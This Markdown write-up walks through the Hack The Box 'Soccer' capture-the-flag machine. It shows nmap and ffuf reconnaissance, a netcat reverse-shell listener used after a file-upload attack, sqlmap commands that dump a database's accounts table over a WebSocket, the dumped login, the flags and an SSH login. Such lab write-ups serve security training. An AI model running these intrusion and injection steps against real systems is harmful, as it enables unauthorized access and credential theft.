# Soccer Machine 
![alt text](assets/soccer.png)
## Tools 
- Nmap 
- Burp Suit
- SQLmap 
- Ffuf

## Vuln 
- SQL Injection

## Skills
- Upload file attack
- SQLi Exploit


## Flags
- User Flag: 76bbced4fb6b47f52639cf02f0c4cb52
- Root Flag: 363a5d1dd27dbbf10951a639a567bc66

# Practice
## Scanning
<pre>
$ nmap -sV -sC -sS 10.10.11.194 -v 
</pre> 
![alt text](assets/image.png)

### Mapping IP 
<pre>
$ echo "10.10.11.194\tsoccer.htb" | sudo tee -a /etc/hosts
</pre>
![alt text](assets/image-1.png)


### Fuzzing 
<pre>
$ ffuf -w /home/luke/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -u http://soccer.htb/FUZZ -t 200 
</pre>
![alt text](assets/image-2.png)

### Attack
#### Upload File Attack 
- Open port
<pre>
$ nc -lnvp 4444
</pre>
- Upload shellcode
![alt text](assets/image-3.png)
- Show VHOST

    ![alt text](assets/image-4.png)

### SQLi Exploit
#### Mapping
<pre>
$ echo "10.10.11.194\tsoc-player.soccer.htb" | sudo tee -a /etc/hosts
</pre>
#### Check SQLi 
![alt text](assets/image-5.png)
#### Exploit
- Check Source code Front-end
![alt text](assets/image-6.png)
- Check Requests
![alt text](assets/image-7.png)
- Show Database
<pre>
$ sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "*"}' --threads 10 --level 5 --risk 3 --batch -dbs
</pre>
![alt text](assets/image-8.png)
- Show Tables
<pre>
$ sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "*"}' --threads 10 --level 5 --risk 3 --batch -D soccer_db --tables 
</pre>
![alt text](assets/image-9.png)
- Get Info
<pre>
$ sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "*"}' --threads 10 --level 5 --risk 3 --batch -D soccer_db -T accounts --dump
</pre>
![alt text](assets/image-10.png)
=> username: player </br>
=> Password: PlayerOftheMatch2022

### Connect to Server
<pre>
$ ssh player@10.10.11.194 
</pre>
![alt text](assets/image-13.png)

## Privilege escalation
![alt text](assets/image-12.png)